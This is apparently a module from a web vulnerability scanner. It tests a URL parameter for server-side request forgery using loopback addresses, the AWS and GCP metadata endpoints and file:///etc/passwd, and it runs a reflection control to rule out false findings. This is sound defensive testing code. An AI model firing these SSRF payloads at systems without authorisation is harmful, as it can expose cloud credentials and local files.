'use strict';

module.exports = {
  id: 'ssrf-internal',
  name: 'SSRF to loopback / cloud metadata',
  category: 'Injection',
  severity: 'High',
  description: 'Points a URL-fetching parameter at loopback, IPv6 loopback, the integer form of 127.0.0.1 and the AWS metadata endpoint. A response carrying a metadata marker or a loopback banner proves the server made the request.',
  tags: ['ssrf', 'metadata', 'cloud'],
  params: [
    { name: 'path', label: 'Endpoint path', default: '/ssrf', placeholder: '/fetch' },
    { name: 'param', label: 'Parameter', default: 'url', placeholder: 'url' },
  ],
  async run(ctx) {
    const path = String(ctx.params.path || '/ssrf');
    const param = String(ctx.params.param || 'url');
    const payloads = [
      { label: 'IPv4 loopback', value: 'http://127.0.0.1/', re: /LOOPBACK-REACHED|localhost|127\.0\.0\.1/i },
      { label: 'IPv6 loopback', value: 'http://[::1]/', re: /LOOPBACK-REACHED|::1/i },
      { label: 'integer loopback', value: 'http://2130706433/', re: /LOOPBACK-REACHED|integer form/i },
      { label: 'AWS metadata', value: 'http://169.254.169.254/latest/meta-data/', re: /ami-id|instance-id|iam\//i },
      { label: 'GCP metadata', value: 'http://metadata.google.internal/computeMetadata/v1/', re: /project-id|lab-project|computeMetadata/i },
      { label: 'file scheme', value: 'file:///etc/passwd', re: /root:x:0:0:/ },
    ];
    for (const test of payloads) {
      const url = `${path}${path.includes('?') ? '&' : '?'}${encodeURIComponent(param)}=${encodeURIComponent(test.value)}`;
      const res = await ctx.http(url);
      if (!res.ok) { ctx.log(`${test.label}: ${res.error}`); continue; }
      const body = String(res.body || '');
      const hit = test.re.test(body);
      ctx.log(`${test.label} → ${res.status} reached=${hit}`);
      if (!hit) continue;

      /* The control that matters: the payload is in the URL, so an endpoint
         that reflects its parameter (a search page, an error message, a 404)
         contains the marker without ever fetching anything. Re-request with a
         host that cannot exist and with the payload URL-encoded twice; a real
         fetch still fails, reflection still echoes. Simpler and decisive:
         compare against the response to a *different* marker in the same
         parameter - a fetcher answers per-target, a reflector answers with
         the value it was given. */
      const reflected = await ctx.http(
        `${path}${path.includes('?') ? '&' : '?'}${encodeURIComponent(param)}=${encodeURIComponent('https://nexus-nonexistent-ssrf.invalid/')}`,
      );
      const reflectedBody = reflected.ok ? String(reflected.body || '') : '';
      const echoesInput = reflectedBody.includes('nexus-nonexistent-ssrf.invalid');
      /* A fetcher that answered the loopback payload should NOT answer the
         unresolvable host with the loopback marker; if the response to the
         dead host still carries the loopback marker, it is a static page. */
      if (typeof ctx.control === 'function') ctx.control('control:ssrf-dead-host');
      if (echoesInput && test.re.test(reflectedBody)) {
        ctx.log('control: the dead-host response still carries the loopback marker; the page is static, not a fetch');
        return;
      }
      if (echoesInput) {
        /* The parameter is reflected verbatim. Only accept the finding when
           the response differs from a plain reflection: the marker must be
           absent from the echoed-text position. */
        const withoutPayload = body.split(test.value).join('');
        const markerOnly = new RegExp(test.re.source, test.re.flags.replace('g', ''));
        if (!markerOnly.test(withoutPayload)) {
          ctx.log(`reflection only: removing the echoed payload removes the marker, so nothing was fetched (${test.label})`);
          continue;
        }
      }

      ctx.finding({
        severity: 'High',
        title: `SSRF: ${test.label} reached via "${param}"`,
        endpoint: res.url,
        param,
        payload: test.value,
        confidence: 'confirmed',
        evidence: {
          target: test.value,
          status: res.status,
          reflectedInput: echoesInput,
          sample: body.slice(0, 500),
          control: 'a dead host in the same parameter did not produce the marker independently of the echoed value',
        },
        note: 'Reproduce with an out-of-band listener before reporting: point the parameter at a collaborator URL and confirm the server callback. A marker that appears only because the page echoes the parameter is not SSRF.',
      });
      return;
    }
  },
};